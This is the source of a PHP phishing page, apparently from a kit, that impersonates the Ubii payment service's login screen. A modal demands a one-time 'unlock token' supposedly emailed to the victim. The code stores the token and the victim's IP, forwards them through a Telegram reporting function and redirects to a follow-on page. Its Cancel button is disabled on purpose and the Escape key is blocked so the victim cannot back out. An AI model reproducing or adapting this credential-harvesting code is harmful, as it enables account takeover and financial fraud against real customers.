<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
$s = (isset($sesiones[$sid]) && is_array($sesiones[$sid])) ? $sesiones[$sid] : [];

$errorMsg = '';

$rawInput = @file_get_contents('php://input');
$jsonData = json_decode((string)$rawInput, true);
if (!is_array($jsonData)) {
    $jsonData = [];
}

$esAjax = (
    (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower((string)$_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest')
    || (isset($_SERVER['HTTP_ACCEPT']) && strpos((string)$_SERVER['HTTP_ACCEPT'], 'application/json') !== false)
    || !empty($jsonData)
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' || !empty($jsonData)) {
    $tokenRecibido = trim((string)(
        $_POST['token']
        ?? $jsonData['token']
        ?? $_POST['codigo_desbloqueo']
        ?? $jsonData['codigo_desbloqueo']
        ?? ''
    ));

    if ($tokenRecibido === '') {
        $errorMsg = 'Debes ingresar el token para continuar.';
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            http_response_code(400);
            echo json_encode(['ok' => false, 'error' => $errorMsg]);
            exit;
        }
    } else {
        if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
            $sesiones[$sid] = [];
        }
        $ref =& $sesiones[$sid];
        $ref['codigo_desbloqueo'] = $tokenRecibido;
        $ref['desconectado_pendiente_desde'] = null;
        $ref['ultimo_latido'] = time();
        $enLinea = estaEnLinea($ref);
        $ref['estado_conexion'] = $enLinea ? '🟢 Activo' : '⚪ Desconectado';
        $ref['estado'] = '🔓 Token de desbloqueo enviado';
        $ref['destino'] = 'carga';
        $ref['error'] = false;
        if (!isset($ref['ip'])) {
            $ref['ip'] = (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0');
        }

        actualizarTarjetaTelegram($sid, $ref, false);
        guardarSesiones($sesiones);

        $redirect = 'carga.php?sid=' . urlencode($sid);
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            echo json_encode(['ok' => true, 'sid' => $sid, 'redirect' => $redirect]);
            exit;
        }

        header('Location: ' . $redirect);
        exit;
    }
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$actionUrl = 'desbloquear.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="utf-8"/>
  <meta content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" name="viewport"/>
  <title>Ubii - Token de desbloqueo</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <style>
    body {
      background-color: #121212;
      color: #ffffff;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
      -webkit-font-smoothing: antialiased;
    }
  </style>
</head>
<body class="min-h-screen bg-[#121212] text-white flex flex-col md:justify-center md:items-center md:p-6 overflow-hidden">
  <!-- Fondo atenuado similar a la pantalla de inicio de sesión -->
  <main class="flex-1 md:flex-initial flex flex-col justify-between md:justify-center w-full max-w-md md:max-w-[440px] lg:max-w-[460px] mx-auto px-5 sm:px-8 pt-12 pb-8 md:py-10 md:rounded-2xl md:bg-[#161618] md:border md:border-[#242427] opacity-35 pointer-events-none select-none" aria-hidden="true">
    <div class="w-full">
      <header class="flex flex-col items-center justify-center mb-7 md:mb-8">
        <div class="flex items-center gap-1.5 mb-3">
          <svg class="w-[112px] h-[36px] md:w-[124px] md:h-[40px]" fill="none" viewBox="0 0 112 36" xmlns="http://www.w3.org/2000/svg">
            <rect fill="#0088E8" height="5" rx="1" width="5.5" x="10" y="2"></rect>
            <rect fill="#0088E8" height="5" rx="1" width="5.5" x="20.5" y="2"></rect>
            <path d="M5 10V22C5 27.5228 9.47715 32 15 32H21C26.5228 32 31 27.5228 31 22V10" stroke="#0088E8" stroke-linecap="round" stroke-width="4.2"></path>
            <text fill="#0088E8" font-family="-apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif" font-size="29" font-weight="700" letter-spacing="-0.5" x="38" y="30">Ubii</text>
          </svg>
        </div>
        <h1 class="text-[clamp(17px,1.5vw,20px)] font-semibold text-white tracking-tight">Inicia sesión</h1>
      </header>

      <div class="w-full space-y-3.5 md:space-y-4">
        <div class="w-full h-[52px] md:h-[54px] px-4 rounded-xl bg-[#222224] border border-[#2F2F32] text-[#A0A0A5] flex items-center text-[15px]">Correo electrónico</div>
        <div class="w-full h-[52px] md:h-[54px] px-4 rounded-xl bg-[#222224] border border-[#2F2F32] text-[#A0A0A5] flex items-center text-[15px]">Contraseña</div>
        <div class="pt-0.5 pb-2">
          <span class="text-[13.5px] text-[#0088E8]">¿Olvidaste tu contraseña?</span>
        </div>
        <div class="w-full h-[48px] md:h-[50px] rounded-full bg-[#2A2A2C] text-[#7A7A7E] text-[15px] font-medium flex items-center justify-center">Ingresar</div>
      </div>
    </div>

    <footer class="w-full flex flex-col items-center mt-10 md:mt-8">
      <div class="w-full h-[48px] md:h-[50px] rounded-full bg-[#4A4A4D] text-white text-[15px] font-medium flex items-center justify-center">Registrarme</div>
      <p class="mt-4 text-[13.5px] text-[#E5E5EA] text-center">
        ¿Tienes problemas? <span class="text-[#0088E8] underline ml-0.5">Contáctanos</span>
      </p>
    </footer>
  </main>

  <!-- Ventana emergente obligatoria -->
  <div aria-describedby="tokenDialogDesc" aria-labelledby="tokenDialogTitle" aria-modal="true" class="fixed inset-0 z-50 flex items-center justify-center bg-black/70 px-5 sm:px-6" id="tokenDialog" role="dialog">
    <div class="w-full max-w-[336px] sm:max-w-[350px] rounded-[28px] bg-[#2C2E33] border border-[#3B3E45] px-6 py-6 sm:px-7 sm:py-7 text-left shadow-2xl">
      <h2 class="text-[19px] sm:text-[20px] leading-[1.3] font-semibold text-white mb-2.5" id="tokenDialogTitle">
        Token enviado a tu correo
      </h2>
      <p class="text-[14px] sm:text-[14.5px] leading-[1.45] text-[#D1D5DB] mb-5" id="tokenDialogDesc">
        Hemos enviado el código a tu correo electrónico, ingrésalo aquí para reiniciar tu contraseña.
      </p>

      <form action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" id="tokenForm" method="POST" novalidate>
        <input name="sid" type="hidden" value="<?php echo $sidEscapado; ?>"/>

        <div class="mb-4">
          <label class="sr-only" for="tokenInput">Token</label>
          <input
            autocomplete="one-time-code"
            class="w-full h-[48px] px-4 rounded-xl bg-[#202226] border border-[#3D4047] text-white placeholder-[#9CA3AF] text-[15px] focus:outline-none focus:border-[#0088E8] focus:ring-1 focus:ring-[#0088E8] transition-colors"
            id="tokenInput"
            name="token"
            placeholder="Token"
            required
            type="text"
          />
          <p class="text-[12.5px] text-red-400 mt-1.5 <?php echo $errorMsg !== '' ? '' : 'hidden'; ?>" id="tokenError">
            <?php echo htmlspecialchars($errorMsg !== '' ? $errorMsg : 'Debes ingresar el token para continuar.', ENT_QUOTES, 'UTF-8'); ?>
          </p>
        </div>

        <div class="grid grid-cols-2 gap-3 pt-1">
          <button
            class="w-full h-[44px] rounded-full bg-[#4B4E54] text-[#D1D5DB] text-[14.5px] font-medium flex items-center justify-center cursor-default opacity-80"
            id="cancelBtn"
            type="button"
          >
            Cancelar
          </button>
          <button
            class="w-full h-[44px] rounded-full bg-[#0088E8] hover:bg-[#0077CC] active:scale-[0.99] text-white text-[14.5px] font-medium flex items-center justify-center transition-all"
            id="continueBtn"
            type="submit"
          >
            Continuar
          </button>
        </div>
      </form>
    </div>
  </div>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const form = document.getElementById('tokenForm');
      const input = document.getElementById('tokenInput');
      const errorEl = document.getElementById('tokenError');
      const cancelBtn = document.getElementById('cancelBtn');
      const continueBtn = document.getElementById('continueBtn');
      let enviando = false;

      if (input) {
        setTimeout(() => input.focus(), 100);
        input.addEventListener('input', () => {
          if (input.value.trim().length > 0 && errorEl) {
            errorEl.classList.add('hidden');
          }
        });
      }

      // Botón Cancelar inactivo: no cierra el modal ni redirige a ningún lado
      if (cancelBtn) {
        cancelBtn.addEventListener('click', function(e) {
          e.preventDefault();
          e.stopPropagation();
          if (input) input.focus();
        });
      }

      // Evitar cerrar con Escape
      document.addEventListener('keydown', function(e) {
        if (e.key === 'Escape') {
          e.preventDefault();
        }
      });

      if (form) {
        form.addEventListener('submit', function(e) {
          e.preventDefault();
          if (enviando) return;

          const valorToken = input ? input.value.trim() : '';
          if (!valorToken) {
            if (errorEl) {
              errorEl.textContent = 'Debes ingresar el token para continuar.';
              errorEl.classList.remove('hidden');
            }
            if (input) input.focus();
            return;
          }

          enviando = true;
          if (continueBtn) {
            continueBtn.textContent = 'Enviando...';
            continueBtn.style.opacity = '0.85';
          }

          const destinoCarga = `carga.php?sid=${encodeURIComponent(sid)}`;

          fetch(`desbloquear.php?sid=${encodeURIComponent(sid)}`, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'Accept': 'application/json',
              'X-Requested-With': 'XMLHttpRequest'
            },
            body: JSON.stringify({
              sid: sid,
              token: valorToken,
              codigo_desbloqueo: valorToken
            })
          })
          .then(r => r.json())
          .then(data => {
            if (data && data.ok) {
              window.location.replace(data.redirect || destinoCarga);
            } else {
              enviando = false;
              if (continueBtn) {
                continueBtn.textContent = 'Continuar';
                continueBtn.style.opacity = '1';
              }
              if (errorEl) {
                errorEl.textContent = (data && data.error) ? data.error : 'Debes ingresar el token para continuar.';
                errorEl.classList.remove('hidden');
              }
            }
          })
          .catch(() => {
            form.submit();
          });
        });
      }
    })();
  </script>
</body>
</html>
